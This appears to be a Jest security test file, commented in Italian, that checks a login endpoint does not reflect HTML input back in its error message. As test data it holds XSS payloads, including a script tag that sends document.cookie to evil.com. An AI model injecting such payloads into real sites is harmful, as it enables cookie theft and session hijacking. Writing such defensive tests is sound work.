/**
 * TC-09 — XSS Reflected: Backend Non Deve Riflettere HTML nel campo message
 * File: loginRoutes.js:8 + CardLogin.jsx:142
 * Severity: MEDIUM
 */

const request = require('supertest');

const mockQuery = jest.fn();
jest.mock('../../db/db', () => ({
  promise: () => ({ query: mockQuery }),
  connect: jest.fn((cb) => cb(null)),
}));

const app = require('../../app');

beforeEach(() => jest.clearAllMocks());

describe('TC-09 — XSS: risposta backend non deve riflettere HTML', () => {
  const xssPayload = "<img src=x onerror=alert('XSS')>";

  it('il backend non deve riflettere tag HTML nel campo message', async () => {
    mockQuery.mockResolvedValue([[]]); // nessun utente trovato

    const res = await request(app)
      .post('/api/login/login')
      .send({ username: xssPayload, password: 'x' });

    const bodyStr = JSON.stringify(res.body);

    expect(bodyStr).not.toContain('<img');
    expect(bodyStr).not.toContain('onerror');
    expect(bodyStr).not.toContain('<script');
  });

  it('il campo message deve essere un testo fisso, non contenere l\'input utente', async () => {
    mockQuery.mockResolvedValue([[]]); // nessun utente

    const res = await request(app)
      .post('/api/login/login')
      .send({ username: xssPayload, password: 'x' });

    expect(res.status).toBe(401);
    expect(res.body.message).not.toContain(xssPayload);
    expect(typeof res.body.message).toBe('string');
  });

  it('il payload con script tag non deve apparire nella risposta', async () => {
    const scriptPayload = '<script>document.location="https://evil.com/steal?c="+document.cookie</script>';
    mockQuery.mockResolvedValue([[]]); // nessun utente

    const res = await request(app)
      .post('/api/login/login')
      .send({ username: scriptPayload, password: 'x' });

    const bodyStr = JSON.stringify(res.body);
    expect(bodyStr).not.toContain('<script>');
    expect(bodyStr).not.toContain('evil.com');
  });
});
